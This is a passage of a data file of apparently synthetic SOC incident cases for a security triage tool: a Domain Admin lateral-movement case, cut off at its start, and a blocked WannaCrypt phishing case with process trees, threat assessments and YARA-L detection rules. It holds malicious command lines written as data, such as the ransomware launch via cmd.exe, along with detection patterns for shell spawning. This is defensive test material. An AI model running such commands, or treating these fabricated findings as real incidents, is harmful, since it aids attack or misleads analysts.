        required_privileges: "Domain Admin Service Account Token (admin-domain-sa)",
        required_conditions: [
          "Valid Domain Admin Credentials",
          "WinRM / SMB network access to Domain Controller (DC-SRV-01)"
        ],
        observed_conditions: [
          "Domain Admin credentials for admin-domain-sa validated against DC Kerberos",
          "Network connectivity active from 10.0.4.52 (ADMIN-PC-12)",
          "WinRM service active on target DC-SRV-01"
        ],
        missing_conditions: [],
        satisfied_conditions: [
          "Domain Admin Privileges",
          "Network Port 5985/5986 WinRM Accessibility",
          "Target Host OS Compatibility"
        ],
        reasoning: "Threat is fully viable. The adversary possessed active Domain Admin service account credentials and reachable WinRM RPC endpoints on DC-SRV-01."
      },
      detection: {
        rule_name: "YARA_L_UNAUTHORIZED_DC_ADMIN_REMOTE_LOGON",
        rule_language: "YARA-L",
        current_rule_quality: "EFFECTIVE",
        strengths: [
          "Successfully detected static service account logon from non-approved IP subnet",
          "Triggered immediate playbook containment session kill"
        ],
        weaknesses: [
          "Does not monitor post-logon PowerShell command transcript logs automatically"
        ],
        false_positive_risk: "LOW",
        false_negative_risk: "LOW",
        current_rule_code: `rule YARA_L_UNAUTHORIZED_DC_ADMIN_REMOTE_LOGON {
  meta:
    author = "SOC Detection Engine"
    description = "Triggers on Domain Admin service account remote logons from non-static IP subnets"
  events:
    $e.metadata.event_type = "USER_LOGIN"
    $e.target.user.userid = "admin-domain-sa"
    $e.principal.ip != "10.0.4.10"
  condition:
    $e
}`,
        proposed_rule_code: `rule YARA_L_DC_SERVICE_ACCOUNT_LATERAL_MOVEMENT {
  meta:
    author = "SOC Pipeline Threat Assessment Engine"
    description = "Detects non-interactive service account remote logons coupled with interactive process creation on DCs"
  events:
    $login.metadata.event_type = "USER_LOGIN"
    $login.target.user.userid = $user
    $login.target.asset.hostname = "DC-SRV-01"
    $login.principal.ip != "10.0.4.10"

    $proc.metadata.event_type = "PROCESS_LAUNCH"
    $proc.principal.user.userid = $user
    $proc.target.process.file.full_path = /\\\\(cmd|powershell)\\.exe$/i
  match:
    $user over 2m
  condition:
    $login and $proc
}`,
        proposed_rule_changes: [
          "Correlated remote login event with immediate child process creation (cmd/powershell)",
          "Added 2-minute temporal match window to filter out benign automated service heartbeats"
        ],
        recommendations: [
          {
            priority: "HIGH",
            recommendation: "Rotate admin-domain-sa Service Account Password",
            reason: "Active credentials were utilized from an unauthorized workstation IP.",
            expected_effect: "Prevents secondary authentication attempts using compromised NTLM hashes or kerberos tickets."
          }
        ]
      },
      evidenceCategorization: {
        observed: [
          "Event Code 4624 logged for admin-domain-sa from 10.0.4.52 to DC-SRV-01",
          "PowerShell process execution with remote download payload",
          "Session termination executed by SOAR playbook"
        ],
        derived: [
          "Workstation ADMIN-PC-12 (10.0.4.52) is likely compromised or used as a pivot point"
        ],
        assumed: [
          "Service account credentials were stolen via LSASS memory dump on ADMIN-PC-12"
        ],
        unknown: [
          "Exact initial access vector on ADMIN-PC-12 prior to lateral movement"
        ]
      },
      overall_assessment: "Unauthorized lateral movement using Domain Admin service account credentials occurred on DC-SRV-01. Session was killed by playbook, but credentials must be rotated immediately.",
      evidence_gaps: [
        "PowerShell transcript logs on DC-SRV-01 during 22:12-22:17 UTC window"
      ],
      recommended_actions: [
        "Rotate password for service account admin-domain-sa immediately",
        "Isolate ADMIN-PC-12 (10.0.4.52) for forensic memory imaging"
      ]
    }
  },
  ransomware_phishing: {
    name: "Case 3: Ransomware Execution Blocked",
    description: "Suspicious document download leading to automated lock alert on a finance team endpoint.",
    rawText: `=== SOAR Case 10811 Export ===
Case ID: CAS-998110
SOAR Case URL: https://vertiv.backstory.chronicle.security/cases/CAS-998110
Subject: Ransomware:Win32/WannaCrypt Blocked on US-L-10292
Owner: Automated-Containment
Severity: Critical
Status: Resolved
Created: 2026-08-01T15:30:00Z

=== Alert Logs ===
Event: Malicious PDF Attachment Execution
FileName: Invoice_August2026.pdf
FullPath: C:\\Users\\mary.johnson\\Downloads\\Invoice_August2026.pdf
Detection: Trojan:Win32/WannaCrypt.R!rsm
Status: Blocked & Quarantined
Logged User: mary.johnson

=== 7AI Automated Investigation Comment ===
By: Automation
Comment: 7AI has completed an investigation with determination: True Positive - Phishing Payload & Ransomware Blocked. Malicious PDF attachment execution quarantined on US-L-10292. No active encryption activity detected. **Additional Details** https://app.sevenai.com/investigations/7ai-inv-998110
`,
    blocks: [
      {
        id: "b301",
        type: "Case Metadata",
        text: "SOAR Case 10811: Ransomware containment block for US-L-10292.",
        timestamp: "2026-08-01T15:30:00Z"
      }
    ],
    entities: [
      {
        value: "Invoice_August2026.pdf",
        type: "File",
        mentions: ["b301"]
      },
      {
        value: "mary.johnson",
        type: "User",
        mentions: ["b301"]
      }
    ],
    normalized: [
      {
        field: "File Type",
        original: "PDF Extension (.pdf)",
        normalized: "PDF Document",
        explanation: "Normalized extension suffix to unified PDF Document classification."
      }
    ],
    attributions: [],
    timeline: [],
    nodes: [],
    links: [],
    conflicts: [],
    gaps: [],
    reliability: [],
    decisionTree: [],
    mappings: [],
    kbEnrichment: [],
    validation: [],
    report: {
      title: "SOC Incident Report: Phishing-Delivered WannaCrypt Ransomware Prevented",
      severity: "Critical",
      verdict: "True Positive",
      summary: "Phishing invoice execution attempted on US-L-10292. Malware was blocked and quarantined instantly by local antivirus.",
      introduction: "This document reviews the phishing-delivered ransomware payload block logged on US-L-10292.",
      objectives: "Prevent execution, identify delivery link, audit secondary endpoints for matching PDF invoice.",
      initialAssessment: "High security confidence. Local endpoint antivirus intercepted the process before file encryption modules could spawn.",
      sourceRankingNotes: "Endpoint logs preferred for quarantine confirmations.",
      technicalFindings: "Malicious Invoice_August2026.pdf was downloaded by mary.johnson from her webmail. Local sandbox blocks verified.",
      conclusions: "True Positive incident with successful prevention. No active host encryption logged.",
      recommendations: [
        "ISOLATION: Quarantine US-L-10292 instantly.",
        "INVESTIGATION: Check exchange server to see if other company users received emails with identical attachment name 'Invoice_August2026.pdf'."
      ]
    },
    processTree: [
      {
        id: "p301",
        name: "outlook.exe",
        pid: "4012",
        ppid: "3020",
        commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\outlook.exe"',
        user: "mary.johnson",
        timestamp: "2026-08-01 15:10:00",
        status: "running",
        path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\outlook.exe"
      },
      {
        id: "p302",
        name: "AcroRd32.exe",
        pid: "5040",
        ppid: "4012",
        commandLine: '"C:\\Program Files (x86)\\Adobe\\Acrobat Reader DC\\Reader\\AcroRd32.exe" "C:\\Users\\mary.johnson\\Downloads\\Invoice_August2026.pdf"',
        user: "mary.johnson",
        timestamp: "2026-08-01 15:28:45",
        status: "running",
        path: "C:\\Program Files (x86)\\Adobe\\Acrobat Reader DC\\Reader\\AcroRd32.exe"
      },
      {
        id: "p303",
        name: "cmd.exe",
        pid: "6020",
        ppid: "5040",
        commandLine: 'cmd.exe /c "C:\\Temp\\WannaCrypt.exe"',
        user: "mary.johnson",
        timestamp: "2026-08-01 15:29:50",
        status: "malicious",
        path: "C:\\Windows\\System32\\cmd.exe"
      },
      {
        id: "p304",
        name: "WannaCrypt.exe",
        pid: "6100",
        ppid: "6020",
        commandLine: "C:\\Temp\\WannaCrypt.exe -encrypt",
        user: "mary.johnson",
        timestamp: "2026-08-01 15:30:00",
        status: "blocked",
        path: "C:\\Temp\\WannaCrypt.exe"
      }
    ],
    threatValidation: {
      execution: {
        verdict: "EXECUTION_BLOCKED",
        confidence: 0.96,
        execution_time: "2026-08-01T15:30:00Z",
        executing_process: "WannaCrypt.exe",
        parent_process: "cmd.exe (PID 6020)",
        command_line: "C:\\Temp\\WannaCrypt.exe -encrypt",
        execution_chain: [
          "outlook.exe (Email Attachment Received)",
          "AcroRd32.exe (User Opened Invoice_August2026.pdf)",
          "cmd.exe (Embedded Script Execution Attempt)",
          "WannaCrypt.exe (Blocked & Quarantined by Antivirus)"
        ],
        evidence: [
          "Local EDR Event ID logged 'Status: Blocked & Quarantined' for WannaCrypt.exe in C:\\Temp",
          "No .wry or .WNCRY encrypted files detected on host US-L-10292",
          "Host process tree shows AcroRd32 spawned cmd.exe which attempted PE execution"
        ],
        reasoning: "Malicious PDF attachment attempted to drop and execute WannaCrypt ransomware via Adobe Reader process tree, but endpoint antivirus intercepted and quarantined the payload before file encryption could occur."
      },
      viability: {
        verdict: "VIABLE",
        confidence: 0.88,
        target_os: "Windows 10 Pro x64 (US-L-10292)",
        target_arch: "x64",
        required_privileges: "Standard User Token (mary.johnson)",
        required_conditions: [
          "Adobe Acrobat Reader installed",
          "Writable user C:\\Temp directory",
          "User opening email attachment"
        ],
        observed_conditions: [
          "Adobe Reader AcroRd32.exe actively running and opened PDF attachment",
          "File dropped to C:\\Temp by embedded PDF javascript runner",
          "User mary.johnson logged in interactively"
        ],
        missing_conditions: [
          "Antivirus evasion capability missing in ransomware payload"
        ],
        satisfied_conditions: [
          "PDF Reader execution context",
          "Writable file path",
          "User interaction"
        ],
        reasoning: "The ransomware dropper was viable against the target client endpoint application context (Adobe Reader PDF execution), but failed due to immediate endpoint signature detection."
      },
      detection: {
        rule_name: "YARA_L_RANSOMWARE_PDF_PROCESS_SPAWN",
        rule_language: "YARA-L",
        current_rule_quality: "EFFECTIVE",
        strengths: [
          "Successfully caught PDF reader spawning command interpreter and executable in C:\\Temp",
          "Antivirus quarantined binary before disk encryption phase"
        ],
        weaknesses: [
          "Email gateway allowed weaponized PDF attachment into user mailbox"
        ],
        false_positive_risk: "LOW",
        false_negative_risk: "LOW",
        current_rule_code: `rule YARA_L_RANSOMWARE_PDF_PROCESS_SPAWN {
  meta:
    author = "SOC Detection Team"
    description = "Triggers on AcroRd32 spawning cmd.exe or executable payload"
  events:
    $p.target.process.file.full_path = /\\\\AcroRd32\\.exe$/i
    $c.parent.process.file.full_path = $p.target.process.file.full_path
  condition:
    $p and $c
}`,
        proposed_rule_code: `rule YARA_L_PDF_READER_CHILD_PROCESS_DROPPER {
  meta:
    author = "SOC Pipeline Threat Assessment Engine"
    description = "Detects PDF reader spawning shell commands with write actions in Temp directories"
  events:
    $p.target.process.file.full_path = /\\\\(AcroRd32|Acrobat|FoxitReader)\\.exe$/i
    $c.parent.process.file.full_path = $p.target.process.file.full_path
    $c.target.process.command_line = /\\\\Temp\\\\.*\\.exe/i
  condition:
    $p and $c
}`,
        proposed_rule_changes: [
          "Expanded PDF reader binary path regex to cover Acrobat Pro and Foxit Reader",
          "Added specific command line match for executable payloads in Temp folder"
        ],
        recommendations: [
          {
            priority: "HIGH",
            recommendation: "Block Weaponized PDF Scripts at Email Gateway",
            reason: "Preventing weaponized PDF attachments at the mail server eliminates risk of user execution.",
            expected_effect: "Reduces phishing-delivered malware ingress by ~60%."
          }
        ]
      },
      evidenceCategorization: {
        observed: [
          "AcroRd32 opened Invoice_August2026.pdf",
          "WannaCrypt.exe blocked & quarantined in C:\\Temp",
          "No encrypted files or ransom notes found on disk"
        ],
        derived: [
          "Invoice_August2026.pdf contained an embedded script that wrote WannaCrypt.exe to C:\\Temp"
        ],
        assumed: [
          "Phishing email targeted finance department user mary.johnson"
        ],
        unknown: [
          "Sender IP address and envelope headers of the incoming phishing email"
        ]
      },
      overall_assessment: "Phishing ransomware dropper was BLOCKED and quarantined by endpoint antivirus. No file encryption occurred. Email gateway rule updates recommended.",
      evidence_gaps: [
        "Inbound mail server logs for Invoice_August2026.pdf envelope headers"
      ],
      recommended_actions: [
        "Scan Exchange server for other instances of Invoice_August2026.pdf",
        "Update email gateway attachment filter rules for embedded PDF scripts"
      ]
    }
  }
};
